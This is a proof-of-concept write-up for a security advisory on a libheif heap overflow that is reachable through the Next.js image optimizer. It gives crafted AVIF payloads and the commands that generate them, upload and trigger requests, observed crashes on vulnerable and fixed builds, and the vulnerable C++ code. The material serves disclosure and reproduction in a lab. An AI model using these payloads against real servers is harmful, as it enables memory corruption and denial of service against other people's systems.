# GHSA-2xp9-vwfh-vxw4 — standalone PoC material

All requests below were sent against the harness (`harness/`), vulnerable build
Next.js 15.5.21 + sharp 0.35.3 (libheif 1.23.1), container published on
127.0.0.1:<port> by `lab run h h-vuln --port 3000`.

Payloads:

- `poc_64x40.avif` (627 B) — used by `template.yaml`; 49-byte heap overflow, the server
  survives and answers with a re-encoded WebP.
- `poc_40x64.avif` (627 B) — 1-byte overflow, server survives.
- `poc_64x48.avif` (627 B) — 49-byte overflow, server survives in sharp.
- `poc_128x128.avif` (630 B) — 113-byte overflow, Next.js process aborts
  (`malloc(): invalid size (unsorted)`, exit 134).

Regenerate any of them (needs Python 3 + ffmpeg with libaom-av1):

```
python3 gen_avif_poc.py poc_64x40.avif 64 40 64
python3 gen_avif_poc.py poc_40x64.avif 40 64 64
python3 gen_avif_poc.py poc_128x128.avif 128 128 64
```

## 1. Upload the AVIF (raw body form)

```
POST /api/upload?name=poc.avif HTTP/1.1
Host: 127.0.0.1:<port>
Content-Type: application/octet-stream

<627 bytes of poc/poc_64x40.avif>
```

Observed: `HTTP/1.1 200 OK`, `{"url":"/uploads/poc.avif","size":627}`.

## 2. Upload the AVIF (JSON base64 form — what `template.yaml` uses)

```
POST /api/upload HTTP/1.1
Host: 127.0.0.1:<port>
Content-Type: application/json

{"name":"ghsa-2xp9.avif","data":"<base64 of poc/poc_64x40.avif>"}
```

Observed: `HTTP/1.1 200 OK`, `{"url":"/uploads/ghsa-2xp9.avif","size":627}`.

## 3. Trigger the image optimizer

```
GET /_next/image?url=/uploads/poc.avif&w=640&q=75 HTTP/1.1
Host: 127.0.0.1:<port>
Accept: image/webp
```

Observed on the vulnerable build (64x40 payload):

```
HTTP/1.1 200 OK
Vary: Accept
Cache-Control: public, max-age=60, must-revalidate
Content-Type: image/webp
Content-Disposition: attachment; filename="poc.webp"
Content-Security-Policy: script-src 'none'; frame-src 'none'; sandbox;
X-Nextjs-Cache: MISS
Content-Length: 102

RIFF....WEBPVP8X....ALPH....VP8 ...
```

Observed on the fixed build (Next.js 15.5.24 + sharp 0.35.3) with the same request:

```
HTTP/1.1 200 OK
Content-Type: image/avif
Content-Disposition: attachment; filename="poc.avif"
Content-Length: 627

<the original poc_64x40.avif bytes, unchanged>
```

Observed on the vulnerable build with `poc_128x128.avif`
(`GET /_next/image?url=/uploads/p128.avif&w=640&q=75`):

```
http.client.RemoteDisconnected: Remote end closed connection without response
# lab ps: container Exited (134); lab logs: malloc(): invalid size (unsorted) / Aborted
```

## Minimal vulnerable code (libheif 1.23.1)

```cpp
// libheif/image-items/image_item.cc — decode_image(), alpha attachment
if ((alpha_image->get_width() != img->get_width()) ||
    (alpha_image->get_height() != img->get_height())) {
    std::shared_ptr<HeifPixelImage> scaled_alpha;
    Error err = alpha->scale_nearest_neighbor(scaled_alpha, img->get_width(),
                                              img->get_height(), limits);
    if (err) return err;
    alpha = std::move(scaled_alpha);
}
img->transfer_channel_from_image_as(alpha, channel, heif_channel_Alpha);

// libheif/image/pixelimage.cc — scale_nearest_neighbor()
if (has_channel(heif_channel_Alpha)) {
    // uses the FIRST Alpha plane's bit depth (8)
    out_img->add_channel(heif_channel_Alpha, width, height,
                         get_bits_per_pixel(heif_channel_Alpha), limits);
}
...
for (const auto& component : m_storage) {
    if (plane.m_bit_depth <= 8) { /* 8-bit copy */ }
    else {
        // 10-bit Alpha: 2-byte writes into the 8-bit destination
        uint16_t* out_data = out_img->get_channel_memory<uint16_t>(channel, &out_stride);
        out_stride /= 2;
        for (uint32_t y = 0; y < out_h; y++)
            for (uint32_t x = 0; x < out_w; x++)
                out_data[y * out_stride + x] = in_data[iy * in_stride + ix];
    }
}
```
